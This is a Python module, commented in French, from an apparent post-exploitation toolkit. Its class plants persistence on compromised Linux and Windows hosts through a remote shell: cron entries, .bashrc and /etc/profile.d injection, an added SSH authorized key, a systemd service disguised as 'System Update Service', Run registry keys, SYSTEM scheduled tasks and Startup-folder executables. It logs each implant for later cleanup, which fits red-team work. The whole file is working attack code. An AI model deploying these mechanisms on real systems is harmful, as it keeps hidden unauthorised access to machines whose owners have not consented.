"""
Module  : persistence.py
Description : Maintien d'accès post-exploitation — mécanismes de persistance Linux
              (cron, bashrc, systemd, SSH) et Windows (registry, scheduled tasks,
              startup folder). Chaque mécanisme est loggué pour nettoyage ultérieur.
"""

import datetime
import json
import os
from typing import Dict, List, Any

try:
    from tool_style import ToolStyle
except ImportError:
    class ToolStyle:
        def notify_info(self, m):    print(f"[*] {m}")
        def notify_success(self, m): print(f"[+] {m}")
        def notify_warning(self, m): print(f"[!] {m}")
        def notify_error(self, m):   print(f"[-] {m}")
        def notify_found(self, m):   print(f"[>>] {m}")

from shell_session import ShellSession


class PersistenceManager:
    """
    Installe et supprime des mécanismes de persistance.
    Chaque installation est loggée localement dans cleanup_log.json
    pour permettre un nettoyage propre ultérieur.
    """

    CLEANUP_LOG = os.path.join(os.path.expanduser("~"), "penops_loot", "cleanup_log.json")

    def __init__(self, session: ShellSession):
        self.session = session
        self.style   = ToolStyle()
        self._log: List[Dict] = self._load_log()

    # ── Méthodes Linux ───────────────────────────────────────────────────────

    def add_cron(self, command: str, schedule: str = "* * * * *") -> bool:
        """Ajoute une tâche cron persistante."""
        cron_entry = f"{schedule} {command}"
        cmd = f'(crontab -l 2>/dev/null; echo "{cron_entry}") | crontab -'
        out, err = self.session.exec(cmd)
        ok = not err
        self._record("cron", {"entry": cron_entry, "remove_cmd": f'crontab -l | grep -v "{command}" | crontab -'})
        self._log_result("cron", ok, cron_entry)
        return ok

    def add_bashrc(self, command: str, user: str = "") -> bool:
        """Injecte une commande dans ~/.bashrc ou le profil d'un utilisateur."""
        home = f"/home/{user}" if user else "~"
        target = f"{home}/.bashrc"
        marker = "# penops_persist"
        cmd = f'echo "{command} {marker}" >> {target}'
        out, err = self.session.exec(cmd)
        ok = not err
        self._record("bashrc", {
            "file": target,
            "remove_cmd": f'sed -i "/{marker}/d" {target}',
        })
        self._log_result("bashrc", ok, target)
        return ok

    def add_ssh_key(self, public_key: str, user: str = "") -> bool:
        """Ajoute une clé SSH publique dans authorized_keys."""
        home = f"/home/{user}" if user else "~"
        auth_keys = f"{home}/.ssh/authorized_keys"
        cmd = f'mkdir -p {home}/.ssh && chmod 700 {home}/.ssh && echo "{public_key}" >> {auth_keys} && chmod 600 {auth_keys}'
        out, err = self.session.exec(cmd)
        ok = not err
        self._record("ssh_key", {
            "file": auth_keys,
            "key":  public_key[:40] + "...",
            "remove_cmd": f'sed -i "/{public_key[-20:].strip()}/d" {auth_keys}',
        })
        self._log_result("ssh_key", ok, auth_keys)
        return ok

    def add_systemd_service(
        self,
        name: str,
        command: str,
        user: str = "root",
    ) -> bool:
        """Crée un service systemd persistant qui relance la commande au boot."""
        service_content = (
            f"[Unit]\\nDescription=System Update Service\\n\\n"
            f"[Service]\\nUser={user}\\nExecStart={command}\\nRestart=always\\n"
            f"RestartSec=30\\n\\n"
            f"[Install]\\nWantedBy=multi-user.target"
        )
        service_path = f"/etc/systemd/system/{name}.service"
        cmd = (
            f'echo -e "{service_content}" > {service_path} && '
            f"systemctl daemon-reload && "
            f"systemctl enable {name} && "
            f"systemctl start {name}"
        )
        out, err = self.session.exec(cmd, timeout=20)
        ok = "error" not in err.lower() if err else True
        self._record("systemd", {
            "service": name,
            "path": service_path,
            "remove_cmd": (
                f"systemctl stop {name}; "
                f"systemctl disable {name}; "
                f"rm {service_path}; "
                f"systemctl daemon-reload"
            ),
        })
        self._log_result("systemd", ok, service_path)
        return ok

    def add_profile_d(self, command: str, filename: str = "update.sh") -> bool:
        """Ajoute un script dans /etc/profile.d/ (exécuté pour tout login shell)."""
        path = f"/etc/profile.d/{filename}"
        cmd  = f'echo "#!/bin/bash\\n{command}" > {path} && chmod +x {path}'
        out, err = self.session.exec(cmd)
        ok = not err
        self._record("profile_d", {
            "file": path,
            "remove_cmd": f"rm {path}",
        })
        self._log_result("profile_d", ok, path)
        return ok

    # ── Méthodes Windows ─────────────────────────────────────────────────────

    def add_registry_run(self, name: str, exe_path: str, hive: str = "HKCU") -> bool:
        """Ajoute une clé Run dans le registre Windows (persistance au login)."""
        key   = f"{hive}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        cmd   = f'reg add "{key}" /v "{name}" /t REG_SZ /d "{exe_path}" /f'
        out, err = self.session.exec(cmd)
        ok = "successfully" in out.lower() or not err
        self._record("registry_run", {
            "hive":       hive,
            "name":       name,
            "remove_cmd": f'reg delete "{key}" /v "{name}" /f',
        })
        self._log_result("registry_run", ok, f"{key}\\{name}")
        return ok

    def add_scheduled_task(
        self,
        name: str,
        exe_path: str,
        schedule: str = "ONLOGON",
    ) -> bool:
        """Crée une tâche planifiée Windows."""
        cmd = (
            f'schtasks /create /tn "{name}" /tr "{exe_path}" '
            f'/sc {schedule} /ru SYSTEM /f'
        )
        out, err = self.session.exec(cmd)
        ok = "success" in out.lower()
        self._record("scheduled_task", {
            "name": name,
            "remove_cmd": f'schtasks /delete /tn "{name}" /f',
        })
        self._log_result("scheduled_task", ok, name)
        return ok

    def add_startup_folder(self, exe_path: str, link_name: str = "update.exe") -> bool:
        """Copie un exécutable dans le dossier Startup."""
        startup = "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
        cmd  = f'copy "{exe_path}" "{startup}\\{link_name}" /y'
        out, err = self.session.exec(cmd)
        ok = not err
        self._record("startup_folder", {
            "path": f"{startup}\\{link_name}",
            "remove_cmd": f'del "{startup}\\{link_name}"',
        })
        self._log_result("startup_folder", ok, f"{startup}\\{link_name}")
        return ok

    # ── Nettoyage ─────────────────────────────────────────────────────────────

    def cleanup_all(self) -> List[Dict]:
        """Supprime tous les mécanismes de persistance loggués."""
        results = []
        for entry in self._log:
            remove_cmd = entry.get("remove_cmd", "")
            if not remove_cmd:
                continue
            self.style.notify_info(f"Suppression : {entry['type']} — {remove_cmd[:60]}...")
            out, err = self.session.exec(remove_cmd, timeout=15)
            ok = not err
            results.append({
                "type":    entry["type"],
                "detail":  entry.get("detail", ""),
                "cleaned": ok,
            })
            if ok:
                self.style.notify_success(f"  {entry['type']} supprimé.")
            else:
                self.style.notify_error(f"  {entry['type']} : échec — {err[:60]}")

        # Vider le log après nettoyage
        self._log = []
        self._save_log()
        return results

    # ── Log interne ───────────────────────────────────────────────────────────

    def _record(self, mtype: str, meta: Dict):
        entry = {
            "type":       mtype,
            "timestamp":  datetime.datetime.now().isoformat(),
            "target":     self.session.target,
            **meta,
        }
        self._log.append(entry)
        self._save_log()

    def _log_result(self, mtype: str, ok: bool, detail: str):
        if ok:
            self.style.notify_found(f"Persistance [{mtype}] installée : {detail[:60]}")
        else:
            self.style.notify_error(f"Persistance [{mtype}] échouée : {detail[:60]}")

    def _load_log(self) -> List[Dict]:
        os.makedirs(os.path.dirname(self.CLEANUP_LOG), exist_ok=True)
        if os.path.exists(self.CLEANUP_LOG):
            try:
                with open(self.CLEANUP_LOG, encoding="utf-8") as f:
                    return json.load(f)
            except Exception:
                pass
        return []

    def _save_log(self):
        os.makedirs(os.path.dirname(self.CLEANUP_LOG), exist_ok=True)
        with open(self.CLEANUP_LOG, "w", encoding="utf-8") as f:
            json.dump(self._log, f, indent=2)

    # ── Affichage ────────────────────────────────────────────────────────────

    def display_log(self):
        if not self._log:
            self.style.notify_info("Aucun mécanisme de persistance enregistré.")
            return
        print(f"\n{'='*60}")
        print(f"  PERSISTANCE ACTIVE ({len(self._log)} mécanisme(s))")
        print(f"{'='*60}")
        for e in self._log:
            ts = e.get("timestamp", "?")[:16]
            print(f"  [{ts}] {e['type']:20s} — {e.get('path', e.get('name', e.get('entry', '?')))[:50]}")
        print(f"\n  Cleanup log : {self.CLEANUP_LOG}")
        print()
